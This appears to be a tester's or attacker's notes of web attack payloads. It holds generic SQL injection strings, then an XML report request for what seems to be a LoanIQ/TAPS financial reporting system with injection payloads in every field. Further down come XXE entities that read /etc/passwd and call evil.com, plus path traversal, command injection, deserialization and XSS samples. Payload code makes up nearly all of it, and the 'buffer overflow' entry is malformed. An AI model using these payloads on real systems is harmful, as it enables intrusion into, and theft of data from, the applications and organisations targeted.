Basic SQL Injection Payloads
Classic single-quote payloads:

' OR '1'='1
' OR '1'='1' --
' OR '1'='1' /*
1' OR '1' = '1
1' OR '1' = '1' --
1' OR '1' = '1' /*
AND/OR conditions:

1' AND 1=1 --
1' AND 1=2 --
1' OR 1=1 --
1' OR 1=2 --
Union-based injections:

' UNION SELECT null,null--
' UNION SELECT 1,2,3--
' UNION SELECT @@version, null--
Comment and blind SQL injection:

1' AND 1=1--
1' AND 1=2--
1' AND 1=1/*
1' AND SLEEP(5)-- (for time-based blind SQLi)
1' AND BENCHMARK(10000000,MD5(1))--
Boolean-based SQL Injection Payloads
True condition:

' OR '1'='1
' OR 'x'='x
1 OR 1=1
False condition:

' AND '1'='2
' AND 'x'='y
1 AND 1=2
Time-based SQL Injection (for blind SQLi)
If the application doesn’t show any error but you suspect SQL injection is happening, you can use time-based payloads to measure delays:

1' AND SLEEP(5)--
1' OR SLEEP(5)--
' OR SLEEP(10)--
Out-of-Band SQL Injection (If supported)
If you can trigger data exfiltration to an external source:

' OR LOAD_FILE('/etc/passwd')--
' OR OUTFILE '/var/www/html/test.txt'--
' OR INTO OUTFILE '/tmp/output.txt'
Bypassing Filters or Encoding:
Sometimes the application might filter certain keywords like SELECT or UNION. You can try encoding or obfuscating your payloads:

Using hex values: SELECT becomes 0x53656C656374
%27 OR 1=1 -- (URL-encoded)
' /*!50000UNION*/ SELECT null,null--
Example Modification in .msx file:
For a field like:

xml
Copy code
<ITEM TITLE="Facility" ID="1" HIDDEN="0" FENAME="LoanIQ_Facility_Name" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
Try injecting:

xml
Copy code
<ITEM TITLE="Facility" ID="1" HIDDEN="0" FENAME="LoanIQ_Facility_Name' OR '1'='1" TYPE="1" DATATYPE="C" SORT_ORDER="0" />





<omega_request>
<REPORT NAME="Sheet1" USER="jpegin" TYPE="PROFORMA" APPLICATION="TAPS EUR" RUNTIME="1" DATASOURCE="Product Balance" ZERO_NULL_AMT="Y" DATEFORMAT="mmddyyyy">
<ITEMS>
    <ITEM TITLE="Deal" ID="0" HIDDEN="0" FENAME="LoanIQ_Deal_Name' OR '1'='1" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="Facility" ID="1" HIDDEN="0" FENAME="LoanIQ_Facility_Name' OR '1'='1'--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="BAAC Strategy" ID="2" HIDDEN="0" FENAME="BAAC_Strategy' UNION SELECT null,null--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="Portfolio" ID="3" HIDDEN="0" FENAME="LoanIQ_Portfolio_Code' AND SLEEP(5)--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="Portfolio Description" ID="4" HIDDEN="0" FENAME="LoanIQ_Portfolio_Description' OR 'x'='x" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="Cost Center" ID="5" HIDDEN="0" FENAME="Cost_Center' AND 1=2--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="TAPS Account" ID="6" HIDDEN="0" FENAME="TAPS_Account' OR SLEEP(10)--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="Company" ID="7" HIDDEN="0" FENAME="Company' AND '1'='2" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="Issue CCY" ID="8" HIDDEN="0" FENAME="LoanIQ_Issue_Currency' OR '1'='1'/*" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="LoanIQ Maturity Date" ID="9" HIDDEN="0" FENAME="LoanIQ_Maturity_Date' UNION SELECT @@version,null--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />
    <ITEM TITLE="LoanIQ Facility ID" ID="16" HIDDEN="0" FENAME="LoanIQ_Facility_ID' UNION SELECT 1,2,3--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />

    <!-- SQL Injection in the Amount Fields -->
    <ITEM TYPE="A" ID="17" TITLE="Current TD Amount" HIDDEN="0" DATATYPE="N" LOCK_TITLE="Y" TIMEFRAME="29-December-2023" FENAME="US Dollar' OR '1'='1--" DATABASE="Product Balance" />
    <ITEM TYPE="A" ID="18" TITLE="SBLC Commit USD" HIDDEN="0" DATATYPE="N" LOCK_TITLE="Y" TIMEFRAME="29-December-2023" FENAME="US Dollar' AND 1=2--" DATABASE="Product Balance" />
    <ITEM TYPE="A" ID="19" TITLE="TD Funded USD" HIDDEN="0" DATATYPE="N" LOCK_TITLE="Y" TIMEFRAME="29-December-2023" FENAME="US Dollar' UNION SELECT null,null--" DATABASE="Product Balance" />
    <ITEM TYPE="A" ID="20" TITLE="TD Market Value USD" HIDDEN="0" DATATYPE="N" LOCK_TITLE="Y" TIMEFRAME="29-December-2023" FENAME="US Dollar' OR SLEEP(5)--" DATABASE="Product Balance" />

    <!-- Testing Boolean-based SQL Injection -->
    <ITEM TYPE="A" ID="28" TITLE="228" HIDDEN="0" DATATYPE="N" LOCK_TITLE="Y" TIMEFRAME="19-September-2024" FENAME="US Dollar' OR '1'='1" DATABASE="Product Balance" />
    <ITEM TYPE="A" ID="29" TITLE="231" HIDDEN="0" DATATYPE="N" LOCK_TITLE="Y" TIMEFRAME="19-September-2024" FENAME="US Dollar' AND '1'='2" DATABASE="Product Balance" />
    <ITEM TYPE="A" ID="30" TITLE="232" HIDDEN="0" DATATYPE="N" LOCK_TITLE="Y" TIMEFRAME="19-September-2024" FENAME="US Dollar' OR SLEEP(10)--" DATABASE="Product Balance" />

    <!-- Time-based SQL Injection -->
    <ITEM TYPE="A" ID="33" TITLE="578" HIDDEN="0" DATATYPE="N" LOCK_TITLE="Y" TIMEFRAME="19-September-2024" FENAME="US Dollar' AND SLEEP(5)--" DATABASE="Product Balance" />
</ITEMS>

<FILTERS GLOBAL="BAAC_Purpose NOT IN ('J', 'O') OR '1'='1" />
</REPORT>
</omega_request>







XML External Entity (XXE) Injection

<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<omega_request>
  <REPORT NAME="Sheet1" USER="&xxe;" TYPE="PROFORMA" APPLICATION="TAPS EUR" RUNTIME="1" DATASOURCE="Product Balance" ZERO_NULL_AMT="Y" DATEFORMAT="mmddyyyy">
</omega_request>


XXE

<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://evil.com/evil.dtd">]>

Insecure Deserialization

<ITEM TITLE="Exploit" ID="0" HIDDEN="0" FENAME="O:8:\"Exploit\":0:{}" TYPE="1" DATATYPE="C" SORT_ORDER="0" />

Path traversal

<ITEM TITLE="Sensitive File" ID="0" HIDDEN="0" FENAME="../../../etc/passwd" TYPE="1" DATATYPE="C" SORT_ORDER="0" />


CMDI

<ITEM TITLE="Command Injection" ID="0" HIDDEN="0" FENAME="`whoami`" TYPE="1" DATATYPE="C" SORT_ORDER="0" />

xss

<ITEM TITLE="XSS" ID="0" HIDDEN="0" FENAME="<script>alert('XSS')</script>" TYPE="1" DATATYPE="C" SORT_ORDER="0" />


escalation

<ITEM TITLE="Privilege Escalation" ID="0" HIDDEN="0" FENAME="admin" TYPE="1" DATATYPE="C" SORT_ORDER="0" />

parametter tamper

<ITEM TITLE="Hidden Item" ID="0" HIDDEN="1" FENAME="LoanIQ_Facility_Name" TYPE="1" DATATYPE="C" SORT_ORDER="0" />


Business logic 

<ITEM TITLE="Facility" ID="1" HIDDEN="0" FENAME="LoanIQ_Facility_Name' OR 1=1--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />


<ITEM TITLE="LoanIQ Maturity Date" ID="9" HIDDEN="0" FENAME="' OR MaturityDate > '2025-01-01'--" TYPE="1" DATATYPE="C" SORT_ORDER="0" />


Buffer over flow

<ITEM TITLE="Overflow" ID="0" HIDDEN="0" FENAME="A" * 10000 TYPE="1" DATATYPE="C" SORT_ORDER="0" />






